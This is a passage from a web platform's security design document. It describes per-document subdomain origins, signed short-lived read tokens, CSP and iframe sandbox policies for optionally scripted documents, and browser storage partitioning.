   `decodeDocOriginLabel(label)` succeeds canonically to `hostPublicId`) →
   `withHeadSupport → contentHandler(req, env, ctx, hostPublicId)`.
   - **Mandatory host-to-path binding:** On `GET/HEAD /d/:id/raw` and
     `GET/HEAD /d/:id/v/:n/raw`, `contentHandler` checks
     `id === hostPublicId` **before touching D1** and returns opaque `404` on
     any mismatch. Document A's origin (`<docA>.slopcafe.tech`) can **never**
     serve Document B's bytes (`/d/<docB>/raw`), eliminating cross-document
     origin confusion structurally.
3. **Everything else → opaque `404` (fail closed):**
   - **Bare `slopcafe.tech`** (the content parent apex) → `404` (or optional
     edge `302` → `https://slopcafe.com`, decision #7; never serves documents
     or APIs).
   - Multi-level subdomains (`a.b.slopcafe.tech`), `www.slopcafe.tech`,
     non-canonical/invalid labels (`foo.slopcafe.tech`), `*.workers.dev`,
     preview URLs, stray CNAMEs, or trailing-dot hosts → opaque `404`.

```
   slopcafe.com            ────► ┌─ one Worker, one set of bindings ──────────────────┐
   (app origin, exact)           │  withContentOrigin (outermost, fail-closed)        │
                                 │    host === APP_ORIGIN host                        │
                                 │      → withAudit → wrapWithOAuth → withCors →      │
                                 │        withHeadSupport → innerHandler              │
                                 │        (planes 1, 3, 4 + plane-2 shells framing    │
                                 │         <docid>.slopcafe.tech + Bearer-only API)   │
                                 │                                                    │
   <docid>.slopcafe.tech   ────► │    host matches strict ^([a-z2-7]{27})\.slopcafe.tech$ │
   (per-document origin)         │      (canonical decode → hostPublicId)             │
                                 │      → withHeadSupport → contentHandler            │
                                 │        ONLY:                                       │
                                 │          GET/HEAD /d/:id/raw      (id===hostId)    │
                                 │          GET/HEAD /d/:id/v/:n/raw (id===hostId)    │
                                 │          GET /s/*, /docs, /docs/*,                 │
                                 │              /d/* (not ending in /raw) → 302 APP   │
                                 │        anonymous, ignores Cookie/Authorization,    │
                                 │        no Set-Cookie, no OAuth, no CORS,           │
                                 │        CSP sandbox on every /raw,                  │
                                 │        opaque 404 for everything else              │
                                 │                                                    │
   bare slopcafe.tech,     ────► │    anything else (bare apex unless redirected,     │
   a.b.slopcafe.tech,            │      *.workers.dev, preview URLs, invalid labels)  │
   other Host                    │      → opaque 404 (fail closed)                    │
                                 └────────────────────────────────────────────────────┘
                                             │                    │
                                        D1 (META)             R2 (DOCS)
```

*(When `CONTENT_ORIGIN` is unset, `withContentOrigin` is a zero-cost pass-through
to the existing single-domain stack.)*

**Why syntactic redirects on `<docid>.slopcafe.tech` for `/s/*`, `/docs*`, and
non-`/raw` `/d/*`:** Sanitizer v1.6/v1.7 injects `target="_blank" rel="noopener
noreferrer"` on relative on-platform links (`href="/s/…"`, `href="/d/…"`,
`href="/docs…"`). When document bytes are served from
`https://<docid>.slopcafe.tech/d/:id/raw`, the browser resolves those relative
hrefs against `https://<docid>.slopcafe.tech`. Without routing them back to
`APP_ORIGIN`, every cross-document link in the corpus would 404 — including
links to `/d/<other>/v/<n>`, `/d/<other>/manage`, and `/d/<other>/text`. A
purely syntactic `302` redirect on `<docid>.slopcafe.tech` for `/s/<rest>`,
`/docs` / `/docs/<rest>`, and **any `/d/*` path not ending in `/raw` (or
`/raw/`)** → `${APP_ORIGIN}${pathname}${search}` touches no DB, creates no
existence oracle, preserves `Referrer-Policy: no-referrer`, and keeps stored R2
bytes completely origin-agnostic (preserving single-domain mode and backup
portability). Path validation must ensure the resolved `Location` target can
never leave `APP_ORIGIN` (rejecting leading `//`, backslashes `\`, or any URL
whose `.origin !== APP_ORIGIN` with opaque `404`). In-frame, the shell's exact
`frame-src https://<docid>.slopcafe.tech` blocks the `302` from loading
`slopcafe.com` inside the iframe, while clicked `target="_blank"` anchors on
static docs open normally in a new tab on `slopcafe.com`.

**Why one Worker, not two.** Serving a `/raw` requires a D1 lookup (resolve
`public_id` → `revoked_at` / `visibility` / `published_ver` / `current_ver` →
R2 key + `source_format` + per-version script profile) and an R2 GET. A "thin
proxy" content Worker would still need both bindings — it is not thin. A second
Worker buys *code* blast-radius isolation but **zero** extra *origin* isolation
— that is already won by `<docid>.slopcafe.tech`. Start with one Worker; revisit
only if the threat model later demands code isolation.

## 5. Configuration — the switch and the ladder

Four `[vars]`, following the `DEFAULT_DOCUMENT_VISIBILITY` / `SESSION_EPOCH` /
`CORS_ALLOWED_ORIGINS` / `HOMEPAGE_PUBLIC_ID` single-reader discipline
(non-secret config in gitignored `wrangler.toml`, documented in tracked
`wrangler.toml.example`, declared in `src/env.ts`, and read exclusively through
normalizing helpers in `src/content-origin.ts`):

```toml
[vars]
APP_ORIGIN             = "https://slopcafe.com"   # exact app origin for frame-ancestors & link redirects
CONTENT_ORIGIN         = "https://slopcafe.tech"  # UNSET = single-domain mode; SET = base origin for <docid>.<host>
ALLOW_DOCUMENT_SCRIPTS = "false"                  # JS opt-in; only honorable when CONTENT_ORIGIN is set
CAP_EPOCH              = "1"                      # rotation counter for content capability tokens (default "1")
```

`CONTENT_ORIGIN` carries the **base content origin** (scheme + registrable
parent domain + optional local-dev port); per-document origins are constructed
by prepending `<encodeDocOriginLabel(publicId)>.` to its host (e.g.,
`https://slopcafe.tech` → `https://<docid>.slopcafe.tech`, and in local dev
`http://localhost:8787` → `http://<docid>.localhost:8787`). Origins are parsed
through the same strict canonicalization rules as `normalizeOrigin` in
`src/cors.ts` (scheme + host + optional port; no path, query, fragment,
userinfo, or wildcard). In addition:

- `CONTENT_ORIGIN` and `APP_ORIGIN` must be **distinct origins** — and for
  production non-loopback hosts, distinct registrable domains over `https:` (so
  `<docid>.<content-host>` can never be same-site with `APP_ORIGIN`, nor a
  subdomain of `APP_ORIGIN`). Reject IP-literal `CONTENT_ORIGIN` (cannot take a
  subdomain label; use `http://localhost:8787` in local dev, §12). If
  `CONTENT_ORIGIN` is set without a valid `APP_ORIGIN`, or violates these rules,
  fail closed and log (same discipline as `cors.bad_origin` /
  `HOMEPAGE_PUBLIC_ID`).
- Never allow `http:` for non-loopback `CONTENT_ORIGIN` or `APP_ORIGIN` (plain
  `http://127.0.0.1:…` / `http://localhost:…` stays permitted for `wrangler dev`).

The config **ladder** — each rung gated on the one below, so misconfiguration
fails safe:

1. **`CONTENT_ORIGIN` unset → single-domain, static-only.** Byte-serving is
   same-origin `/d/:id/raw`, shell CSP `frame-src 'self'`, raw CSP
   `frame-ancestors 'self'`, scripts off. Unchanged from today.
   `ALLOW_DOCUMENT_SCRIPTS` is **inert** here — a single-domain deploy *cannot*
   enable scripts (there is no isolated per-document origin to run them on),
   and the code must refuse to honor it.
2. **`CONTENT_ORIGIN` set (with valid, distinct `APP_ORIGIN`) → multi-origin
   per-document serving, static-only.** All browser-framed doc bytes serve from
   `https://<docid>.slopcafe.tech/d/:id/raw`; private docs and historical
   versions carry a capability token. Still static (opaque-origin, scriptless)
   unless rung 3.
3. **`ALLOW_DOCUMENT_SCRIPTS=true` (requires rung 2) → scripts eligible.**
   The served version's per-version script profile (`versions.script_profile`)
   decides which versions receive `sandbox="allow-scripts allow-same-origin"`
   and scripted `RAW_CSP` (§8–§9).

`APP_ORIGIN` is explicit (not derived from the request) because the content
branch must name it *exactly* in `frame-ancestors` (§8) and in syntactic
redirects (§4), while the content request's own `Host` is
`<docid>.slopcafe.tech`, not `slopcafe.com`.

## 6. The content-origin capability token (the private & history bridge)

This is the mechanism that makes constraint #2 (no forced-public) and operator
version-history viewing hold across the cross-site boundary. Every
`<docid>.slopcafe.tech` origin is on a different registrable domain from
`slopcafe.com`, so the operator's host-only `SameSite=Lax` `awh_session` cookie
**structurally cannot reach it** — the content origin's principal is *always
anonymous by construction*. For live public docs that is exactly right. For
**private docs** and for **operator historical-version views** (`/d/:id/v/:n/raw`,
which `src/serve.ts` gates as operator-only for *both* public and private
documents), we authorize the read without the cookie following via a
**short-lived signed capability token**.

**Minted** by the app-origin **shell** handlers (`serveShell` / `serveBySlug`
for private live docs after `canRead` passes; `serveVersionShell` for *every*
historical version — public or private — after `authenticateOperatorRequest`
passes):

```
payload = base64url(JSON{ pv: 1, s: "live" | "version", d: public_id, v: version_no, exp: nowMs + TTL })
token   = payload + "." + hmacSha256Hex(payload, capSigningKey)
```

- **Pure crypto core (`src/content-cap.ts`)** following `src/session.ts`'s exact
  discipline: reuses `hmacSha256Hex` and `timingSafeEqual` from `src/auth.ts`,
  takes explicit `nowMs` / `pepper` / `epoch`, checks the signature **before**
  `JSON.parse`, validates `pv === 1` and finite `exp > nowMs`, and **fails
  closed** (refuses to mint / returns `null` on verify) if `HMAC_PEPPER` is
  unset or empty.
- **`capSigningKey`** derives from `HMAC_PEPPER`, **not** `OPERATOR_TOKEN`:
  `hmacSha256Hex("awh-content-cap/v" + CAP_EPOCH, HMAC_PEPPER)`. `CAP_EPOCH`
  (default `"1"`) is the cheap "invalidate all outstanding caps" knob; rotating
  `HMAC_PEPPER` also invalidates them. Never log the token in application logs
  or `audit_events`. *(Note: Cloudflare Workers Logs (`[observability]`)
  automatically record request URLs including `?t=` query strings inside the
  operator's account — see §14.)*
- **TTL** short (~5 min). The iframe loads once on shell render, so a short life
  is ample; a stale token just means reloading the top-level shell on
  `slopcafe.com`, which re-mints — and lands on the **same `<docid>.slopcafe.tech`
  origin**, so any saved `localStorage`/`IndexedDB` state is preserved across
  token refreshes.
- **Triple binding (`hostPublicId === pathId === token.d`) + explicit scope
  (`s`) + exact version (`v`).** Separating `"live"` from `"version"` guarantees
  a live-doc token cannot be replayed against `/d/:id/v/:n/raw` and a
  historical-version token cannot be replayed against `/d/:id/raw`; binding the
  host label to `pathId` and `token.d` guarantees a token minted for Document A
  can never be redeemed on Document B's origin.

**Verified** on the content branch (`<docid>.slopcafe.tech`), in strict
no-oracle order:

- **`GET /d/:id/raw` (live document):**
  1. Validate `PUBLIC_ID_RE` and enforce **`id === hostPublicId`** (decoded from
     `Host` by `withContentOrigin`). Any mismatch → opaque `404` before D1.
  2. Run the D1 lookup using `SERVED_VER_SQL` (`src/served-version.ts`, issue
     #43). Missing row or `revoked_at` set → opaque `404`. *(The token never
     bypasses this — revoke kills a leaked token instantly.)*
  3. `visibility === "public"` → serve the promoted `published_ver` bytes
     resolved by `SERVED_VER_SQL`, **no token required** (any `?t=` is ignored,
     so a token can never override the publication boundary on a public doc).
  4. `visibility === "private"` → require `?t=`. Constant-time-verify the HMAC,
     check `pv === 1`, `s === "live"`, `exp > now`, and `d === hostPublicId`,
     then look up and serve **exact** version `v` (`version_no = v` on `d` with
     `d.revoked_at IS NULL`); return the same opaque `404` if that version row
     is absent or the document is revoked. Any failure → the **same opaque
     `404`** a missing/private-to-anonymous doc gives. **Never `401`, no
     existence oracle.**
  5. **After** the gate passes, check `If-None-Match` (`ifNoneMatchSatisfied` in
     `src/conditional.ts`) → `304` if matched (preserving no-oracle ordering),
     then stream from R2 (prepending `READER_THEME_PREFIX` for
     `source_format === "markdown"`). Never emit `x-doc-current-version` on the
     content branch (it is a credentialed writer preflight header only).

- **`GET /d/:id/v/:n/raw` (operator historical version — public OR private):**
  1. Validate `PUBLIC_ID_RE`, enforce **`id === hostPublicId`**, and validate
     positive integer `n`.
  2. Require `?t=`. Verify HMAC, `pv === 1`, `s === "version"`, `exp > now`,
     `d === hostPublicId`, and `v === n`. Any failure → opaque `404`. *(Always
     required — even when `doc.visibility === "public"` — because historical and
     unpromoted versions of public documents are operator-only under issue #43.)*
  3. D1 lookup for `(public_id, version_no = n)` with `d.revoked_at IS NULL`.
     Missing or revoked → opaque `404`.
  4. `If-None-Match` → `304` check, then stream from R2 (with Markdown theme
     prefix if `source_format === "markdown"`).

**Private documents opened top-level:** Because the capability token lives in
`?t=`, a user who opens a private scripted document top-level at
`https://<docid>.slopcafe.tech/d/:id/raw?t=<token>` (for example, to obtain
persistent first-party storage in Safari, §10) can load it while the ~5 min
token is fresh. Once the token expires, reloading that tab returns `404` — the
user re-opens via `https://slopcafe.com/d/:id` (which mints a fresh `?t=`) and
lands back on the **exact same `<docid>.slopcafe.tech` origin**, recovering all
saved `localStorage`/`IndexedDB` state. Note that a top-level `?t=` URL appears
in browser history for its short ~5 min TTL (higher local exposure than an
iframe `src`, though still bounded by TTL and instant D1 revoke).

What the token does **not** grant: no write, no operator authority, no
cross-document access, no bypass of existence/`revoked_at`, and no bypass of
`published_ver` on public docs. It is strictly a time-boxed read capability for
one doc-version's bytes on that document's own origin.

## 7. Render flow, end to end

Multi-origin mode, operator viewing a **private** scripted doc (e.g., a game
damage calculator):

1. Browser → `GET https://slopcafe.com/d/:id` (top-level shell, app origin).
   Operator's `awh_session` cookie present → `authenticateOperatorRequest` →
   operator.
2. `canRead(operator, doc)` → true. Shell handler computes the document's stable
   origin `https://<docid>.slopcafe.tech` (`encodeDocOriginLabel(public_id)`)
   and mints a `"live"` capability token (§6) because `doc.visibility ===
   "private"`, pinned to `servedVersion(row)`.
3. Shell HTML returned with
   `<iframe sandbox="allow-scripts allow-same-origin" src="https://<docid>.slopcafe.tech/d/:id/raw?t=<token>" referrerpolicy="no-referrer">`,
   `SHELL_CSP` allowing **exact** `frame-src https://<docid>.slopcafe.tech`
   (§8), `Cross-Origin-Opener-Policy: same-origin`, and a visible "Scripted
   document" marker in the shell chrome. Sandbox flags are derived from the
   **served version's** script profile (`allow-scripts allow-same-origin` when
   rung 3 is on and that version's profile is scripted; static `SANDBOX`
   otherwise — §9).
4. Browser loads the iframe → `GET https://<docid>.slopcafe.tech/d/:id/raw?t=…`
   (per-document content origin; **no app cookie** flows here).
   `withContentOrigin` matches the strict `<docid>.slopcafe.tech` pattern,
   decodes `hostPublicId`, and dispatches to `contentHandler` (bypassing
   OAuth/CORS). Handler checks `id === hostPublicId`, verifies revoke + token
   (§6), reads the served version's script profile, and serves the bytes with
   `frame-ancestors https://slopcafe.com`, `COMMON_HEADERS`, and the matching
   `RAW_CSP` including the HTTP CSP `sandbox` directive (`sandbox allow-scripts
   allow-same-origin` for scripted; `sandbox allow-popups
   allow-popups-to-escape-sandbox` for static).
5. The scripted version runs in its **own unique origin**
   `https://<docid>.slopcafe.tech` (enforced by both the iframe `sandbox`
   attribute and the HTTP CSP `sandbox` header): it can save and read state in
   its own `localStorage` and `IndexedDB`, has **no** app cookies, **no** app
   DOM access (cannot touch `window.parent` / `window.frameElement`), **no**
   other document's storage or DOM, **no** `fetch`/XHR/`WebSocket` under
   `connect-src 'none'` (plus `webrtc 'block'` where supported), and **no**
   popups, modals, or form submissions in v1.
6. On a **static** version rendered from `https://<docid>.slopcafe.tech`, if the
   user clicks a cross-document link `<a href="/s/other-doc">` (or
   `/d/<other>/manage`, `/d/<other>/v/<n>`, `/docs/…`, tagged `target="_blank"
   rel="noopener noreferrer"` by sanitizer v1.6/v1.7), the new tab hits
   `https://<docid>.slopcafe.tech/s/other-doc`, receives a syntactic `302` to
   `https://slopcafe.com/s/other-doc`, and opens normally on the app origin.
   (On a **scripted** version in v1, `allow-popups` is off by design; see §9.)

The other three app-origin shells behave symmetrically:

- **Public `/d/:id` and `/s/:slug`:** identical minus step 2's mint and `?t=`
  (tokenless `https://<docid>.slopcafe.tech/d/:id/raw`, serving `published_ver`,
  with exact `frame-src https://<docid>.slopcafe.tech`).
- **Homepage `/` (`serveHomepage`, `HOMEPAGE_PUBLIC_ID`):** always public,
  embeds tokenless `https://<homepageDocId>.slopcafe.tech/d/${homepageId}/raw`
  with exact `frame-src https://<homepageDocId>.slopcafe.tech`.
- **Historical version `/d/:id/v/:n` (`serveVersionShell`):** operator-only;
  always mints a `"version"` token (for both public and private docs) and embeds
  `https://<docid>.slopcafe.tech/d/:id/v/:n/raw?t=<token>`.

Single-domain mode collapses all four shells back to today's same-origin `/raw`.

## 8. The two-sided CSP handshake, scripted `RAW_CSP` & top-level CSP `sandbox`

Cross-origin embedding requires *both* origins to opt in, so two CSP builders
in `src/serve-policy.ts` move together in multi-origin mode (staying
byte-identical to today's static strings when `CONTENT_ORIGIN` is unset):

- **Shell page (app origin, `SHELL_CSP`):**
  Today's verbatim policy is:
  ```
  default-src 'none'; script-src 'self'; style-src 'unsafe-inline';
  frame-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'
  ```
  In multi-origin mode, because every shell handler already knows the exact
  `public_id` before sending headers, `frame-src 'self'` becomes the **exact**
  per-document origin **`frame-src https://<docid>.slopcafe.tech`** (strictly
  tighter than wildcard `frame-src https://*.slopcafe.tech`: a shell can only
  ever frame its own document's origin). `script-src 'self'` (for `/shell.js`)
  and every other directive stay untouched.
- **Content `/raw` (per-document origin, `RAW_CSP`):**
  Today's verbatim static policy is:
  ```
  default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline' data:;
  font-src 'self' data:; frame-ancestors 'self'; base-uri 'none'; form-action 'none'
  ```
  In multi-origin mode, `frame-ancestors 'self'` becomes
  `frame-ancestors https://slopcafe.com` (built from `APP_ORIGIN`, exact, no
  wildcard), **and every content-origin `/raw` response still carries an HTTP
  CSP `sandbox` directive** — updated cleanly for per-document origins:
  - **Static versions on `<docid>.slopcafe.tech`:** emit
    `sandbox allow-popups allow-popups-to-escape-sandbox` (no `allow-scripts`,
    no `allow-same-origin`), matching the shell's static iframe `SANDBOX` so
    clicked `target="_blank"` links open tabs while forcing an opaque origin
    (`null`) with zero script execution both framed and at top level.
  - **Scripted versions on `<docid>.slopcafe.tech`:** emit
    **`sandbox allow-scripts allow-same-origin`** (no `allow-popups*`, no
    `allow-modals`, no `allow-forms`, no `allow-top-navigation*`, no
    `allow-downloads`).
- **Does Round 2's top-level-navigation CSP `sandbox` still hold?**
  **Yes — and the update to `sandbox allow-scripts allow-same-origin` on
  scripted responses is load-bearing for two reasons:**
  1. **Why omitting `allow-same-origin` from the HTTP header would break
     storage:** A document's effective sandbox is the *intersection of
     permissions* across the `<iframe sandbox="…">` attribute and the HTTP
     `Content-Security-Policy: sandbox …` header. Leaving Round 2's bare
     `sandbox allow-scripts` in the HTTP header would force an opaque origin
     (`null`) even when the iframe sets `allow-same-origin`, breaking
     `localStorage` and `IndexedDB` completely.
  2. **Why keeping HTTP CSP `sandbox allow-scripts allow-same-origin` still
     protects direct top-level navigation:** `frame-ancestors` governs framing
     only and does not stop a user from navigating directly to
     `https://<docid>.slopcafe.tech/d/:id/raw`. Under Round 2's flat
     `slopcafe.tech` apex, the HTTP CSP `sandbox` had to force an opaque origin
     to keep docs from sharing `slopcafe.tech`'s storage. Under per-document
     origins, **the unique subdomain `<docid>.slopcafe.tech` already provides
     cross-document origin isolation** at top level, while HTTP CSP
     `sandbox allow-scripts allow-same-origin` **still enforces every remaining
     sandbox restriction outside the shell** — blocking `window.open()` popups,
     `alert()`/`confirm()`/`prompt()` modals, HTML `<form>` submissions, and
     automatic downloads even in a standalone top-level tab! (And allowing
     top-level navigation is what makes persistent storage possible on Safari;
     see §10 and open decision #5.)
- **Scripted `RAW_CSP` directives (derived from the served version's profile):**
  Under `default-src 'none'` with no `script-src`, browsers block all script
  execution even when `allow-scripts` is set. For **scripted versions only**
  (when rung 3 is on and the served version's profile is scripted), `RAW_CSP`:
  - adds `script-src` matching Kyle's decision on inline/module/eval scripts
    (the baseline self-contained choice is `script-src 'unsafe-inline'`, keeping
    external script hosts blocked; `'unsafe-eval'` / `wasm-unsafe-eval` /
    external CDNs stay off unless explicitly chosen);
  - adds explicit `connect-src 'none'` (blocking `fetch()`, `XMLHttpRequest`,
    `WebSocket`, `EventSource`, and `navigator.sendBeacon()` — **not** total
    exfiltration; see §14 for residual channels) — or Kyle's chosen network
    policy;
  - adds `webrtc 'block'` where supported (blocking WebRTC ICE/STUN/DNS
    exfiltration in supporting engines; residual risk on non-supporting engines
    is tracked in §14);
  - **drops `'self'` from `img-src` and `font-src`** (`img-src data:; font-src
    data:`) so scripted versions cannot issue subresource requests back to
    `<docid>.slopcafe.tech`;
  - sets `sandbox allow-scripts allow-same-origin` (no `allow-popups*` in v1);
  - leaves `worker-src 'none'`, `child-src 'none'`, `object-src 'none'` denied
    by `default-src 'none'` (blocking Service Workers, Web Workers, and nested
    frames).
  Static versions **never** receive `script-src` or `allow-same-origin` even in
  multi-origin mode.
- **App-origin HTML `Cross-Origin-Opener-Policy`:**
  Send `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML pages
  (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`, and the
  document shells) as defense-in-depth isolating browsing context groups from
  any cross-origin window.
- **Subresource `'self'` note:** on static versions, `img-src 'self' data:` and
  `font-src 'self' data:` already carry `data:` (and `style-src 'unsafe-inline'
  data:` supports `<style>` blocks since sanitizer v1.4,
  [`style-support-design.md`](style-support-design.md)). On scripted versions,
  `'self'` is dropped (`img-src data:; font-src data:`). If the proposed curated
  font library ([`font-support-design.md`](font-support-design.md)) later ships
  `/fonts/*`, those static font routes would either also be exposed on the
  content origins (or a dedicated static origin) and explicitly allowlisted in
  `font-src`.

`COMMON_HEADERS` (`Cache-Control: no-store`, `Referrer-Policy: no-referrer`,
`X-Content-Type-Options: nosniff`, `X-Robots-Tag: noindex`) remain on every
`/raw` response so `?t=` tokens never leak via `Referer` and revocations take
effect immediately. In single-domain mode both framing directives collapse back
to `'self'` and nothing changes.

## 9. The JS-support gate (sandbox flags & per-version profile)

Today's static `SANDBOX` (`src/serve-policy.ts`) is:

```ts
export const SANDBOX = "allow-popups allow-popups-to-escape-sandbox";
```

Static versions keep this exact sandbox even on `<docid>.slopcafe.tech`: no
`allow-scripts`, no `allow-same-origin`, no `allow-top-navigation*`.

When scripts are enabled for a served version (rung 3 on, served version's
`script_profile === "scripted"`):

- **Use `sandbox="allow-scripts allow-same-origin"` — enforced in BOTH the
  iframe attribute AND the response HTTP CSP `sandbox` directive.**
  **Why combining `allow-scripts` + `allow-same-origin` is safe here (and ONLY
  here):**
  Standard browser security advice warns *"never combine `allow-scripts` and
  `allow-same-origin` — the embedded document can remove its own `sandbox`
  attribute."* That warning is specifically about **same-origin embedding**
  (where the iframe and its parent shell share an origin): removing the
  `sandbox` attribute on the `<iframe>` DOM element requires reaching
  `window.frameElement` or `window.parent.document`, which the browser's
  Same-Origin Policy allows **only** when iframe and parent are same-origin.
  Under Slopcafe's per-document origin architecture, **three invariants hold
  simultaneously**:
  1. **Cross-site from the embedder (`slopcafe.com`):** The iframe origin is
     `https://<docid>.slopcafe.tech` and the parent shell is
     `https://slopcafe.com`. Because they are cross-origin (and distinct
     registrable domains), `window.frameElement` returns `null` and
     `window.parent.document` throws `SecurityError`. The scripted document
     **cannot** access the shell DOM or strip its own `sandbox` attribute.
  2. **Unique to this single document:** `<docid>` is a lossless encoding of
     this document's 128-bit `public_id`, and `withContentOrigin` +
     `contentHandler` refuse to serve any other document on this host
     (`id === hostPublicId`). No other document shares its origin, DOM,
     `localStorage`, or `IndexedDB`.
  3. **Holds zero app credentials:** `awh_session` and `awh_csrf` are host-only
     cookies on `slopcafe.com` and structurally cannot cross to
     `*.slopcafe.tech`. There are no ambient operator or agent credentials on
     the document's origin.
  *Corollary:* **`allow-scripts allow-same-origin` must NEVER be emitted in
  single-domain mode** (where the iframe would be same-origin with
  `slopcafe.com` — the config ladder in §5 makes rung 3 impossible without
  `CONTENT_ORIGIN` set and verified distinct from `APP_ORIGIN`).
- **Still NO popups in v1 (and no modals, forms, or top-navigation):**
  `src/serve-policy.ts` justifies `allow-popups allow-popups-to-escape-sandbox`
  on static frames on the ground that *"no `allow-scripts` ⇒ no programmatic
  `window.open`; the ONLY way to spawn a popup is a real user click on an
  anchor."* That justification breaks the moment `allow-scripts` turns on:
  `rel="noopener noreferrer"` is injected by the sanitizer on `<a>` anchors
  **only** (`sanitizer/src/lib.rs`), **not** on a script's `window.open()`.
  Under `allow-scripts allow-popups allow-popups-to-escape-sandbox`, a script's
  `window.open()` retains a `WindowProxy` handle to the unsandboxed popup and
  can re-navigate it later, or exfiltrate typed `<input>` values in a popup URL
  on the next click. Therefore, in v1, scripted frames get
  **`sandbox="allow-scripts allow-same-origin"` only** — omitting:
  - `allow-popups` and `allow-popups-to-escape-sandbox` (no `window.open()` or
    popup tabs),
  - `allow-top-navigation` / `allow-top-navigation-by-user-activation` (cannot
    hijack the `slopcafe.com` shell),
  - `allow-modals` (no `alert`/`confirm`/`prompt` DoS),
  - `allow-forms` (blocks HTML `<form>` submission navigation, belt-and-suspenders
    with `form-action 'none'` — **note:** client-side interactive tools like a
    damage calculator using `<input>`, `<select>`, `<textarea>`, `<button>`, and
    `addEventListener` do **not** need `allow-forms`),
  - `allow-downloads`, `allow-pointer-lock`, `allow-orientation-lock`,
    `allow-presentation`.
  Paired with a visible **"Scripted document" marker** in the shell chrome
  (`src/serve-shell.ts`) and `Cross-Origin-Opener-Policy: same-origin` on
  app-origin HTML (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`,
  shells).
- **Per-version script profile (recommended over per-document).** Because `H`
  is sanitized at **write time per version** (`src/document-write.ts`), storing
  a mutable `documents.allow_scripts` boolean breaks down: flipping the flag
  after a write does nothing useful (stored `H` was already stripped off→on, or
  remains script-bearing on→off), `published_ver` and `current_ver` can differ
  in profile, and both `POST /admin/restore` (`src/backup.ts`) and the
  identical-write no-op collapse (`updateDocumentCore`) key on the write-time
  sanitize step. Instead:
  - Record the profile on **`versions`** (e.g., `versions.script_profile TEXT
    NOT NULL DEFAULT 'static' CHECK (script_profile IN ('static', 'scripted'))`,
    paralleling `versions.source_format` from migration `0003`).
  - Derive the iframe `sandbox` attribute and `RAW_CSP` (both in the shells and
    on `/raw` + `/v/:n/raw`) from the **served version's** profile
    (`v.script_profile` via `SERVED_VER_SQL` for live renders, and `version_no
    = ?` for `/v/:n`). Least privilege: static versions keep static `SANDBOX`
    and scriptless `RAW_CSP` even on `<docid>.slopcafe.tech` when rung 3 is on,
    and a historical or promoted static version stays static even if a newer
    draft is scripted.
  - Treat changing a document's profile as a **content write** (minting a new
    version re-sanitized from source `S` through the target profile).
  - Include `script_profile` in `updateDocumentCore`'s **identical-write no-op
    collapse key** (alongside `source_sha256`, `sanitizer_v`, `source_format`,
    title, description, tags, slug), so re-pushing identical source `S` under a
    different profile writes a new version rather than collapsing.
  - Who may select the scripted profile (**operator-only recommended for v1**,
    like `visibility`/`promote`) is tracked under open decision #3.
- **Authoring/sanitizer layer (issue #3):** widening the Rust/WASM sanitizer
  allowlist for scripted versions — `<script>`, interactive elements like
  `<button>`/`<input>`/`<select>`/`<textarea>`/`<canvas>`/`<dialog>`, while
  keeping `on*=` attributes stripped (recommended) — must be a separate profile
  (`sanitize_scripted`) with its **own** version stamp (e.g.,
  `ammonia-scripted-v1.0` stored in `versions.sanitizer_v`) rather than bumping
  the static `sanitizer_version()` (`ammonia-v1.8`). Keeping static `sanitize()`
  and static `sanitizer_version()` unchanged avoids triggering one spurious new
  version on every existing static document's next identical re-push.

## 10. Storage scope, browser partitioning & Safari UX

This section spells out how `localStorage` and `IndexedDB` behave on
`https://<docid>.slopcafe.tech`, because modern browsers treat third-party
iframe storage differently from first-party top-level storage — and Safari in
particular has eviction rules that shape user expectations.

### 10.1 Per-origin isolation & behavior across versions

- **Per-document storage jar:** `localStorage`, `IndexedDB`, `sessionStorage`,
  and the Cache API are scoped strictly by browser origin
  `(scheme, host, port)` = `https://<docid>.slopcafe.tech`. Document A and
  Document B cannot read, enumerate, or overwrite each other's storage.
  (Service Workers remain blocked by `default-src 'none'` / `worker-src 'none'`.)
- **Shared across versions of the same document:** Because the origin derives
  from the document's **stable `public_id`** — never from `version_no` — all
  versions of the same document (v1, v2, v3, …) share the exact same origin and
  therefore the same `localStorage` and `IndexedDB`.
  - **Benefit:** When an agent or operator publishes v2 of a game damage
    calculator (fixing a formula or adding an item), the user's saved loadout in
    `localStorage` survives the update seamlessly.
  - **Authoring discipline:** Scripted documents should parse saved state
    defensively (try/catch around `JSON.parse`, schema version key, defaults for
    newly added fields) so a v2 update degrades cleanly on v1-written state.
  - **Historical previews (`/d/:id/v/:n`):** Because `/d/:id/v/:n/raw` also
    renders on `https://<docid>.slopcafe.tech`, operator previews share that
    document's storage origin. That is useful when previewing a staged draft v2
    before promoting `published_ver` (the operator can verify real
    `localStorage` persistence and migration), with the caveat that opening an
    older `/v/1` can read or overwrite state written by v2. (Only the operator
    can view `/v/:n`; if strict preview isolation is ever wanted later, `/v/:n`
    can drop `allow-same-origin` or use a versioned label.)
  - **Revocation:** Revoking a document stops serving its bytes (`404`); any
    client-side state already stored in a visitor's browser remains inert in
    their local browser storage until cleared or evicted, unreachable by any
    other document.

### 10.2 Browser partitioning of third-party iframe storage

When a user opens `https://slopcafe.com/d/:id` (or `/s/:slug` or `/`), the
top-level site is `slopcafe.com` and the embedded iframe is
`https://<docid>.slopcafe.tech` — a **cross-site (third-party) iframe**.

All three major browser engines (**Chrome**, **Firefox**, **Safari**) implement
**Storage Partitioning (double-keying)**: `localStorage` and `IndexedDB` inside
a third-party iframe are keyed by `(top-level site, frame origin)`:

```
Framed in Slopcafe shell:  partition = (https://slopcafe.com,             https://<docid>.slopcafe.tech)
Opened directly top-level: partition = (https://<docid>.slopcafe.tech,    https://<docid>.slopcafe.tech)
```

Two practical consequences follow directly from partitioning:

1. **Chrome and Firefox persist framed storage reliably across visits:**
   Because Slopcafe's shells always live on `https://slopcafe.com` (whether
   visited via `/d/:id`, `/s/:slug`, or `/`), returning to the document hits the
   exact same partition key `(https://slopcafe.com,
   https://<docid>.slopcafe.tech)`. In both Chrome and Firefox, partitioned
   `localStorage` and `IndexedDB` **persist across browser restarts** until the
   user clears site data or hits storage-pressure eviction. For Kyle's damage
   calculator in Chrome or Firefox, saving state inside the normal
   `slopcafe.com` shell and coming back next week works out of the box.
2. **Framed and top-level views do NOT share storage:** Because their partition
   keys differ, state saved while viewing `https://slopcafe.com/d/:id` is
   invisible if the user later opens `https://<docid>.slopcafe.tech/d/:id/raw`
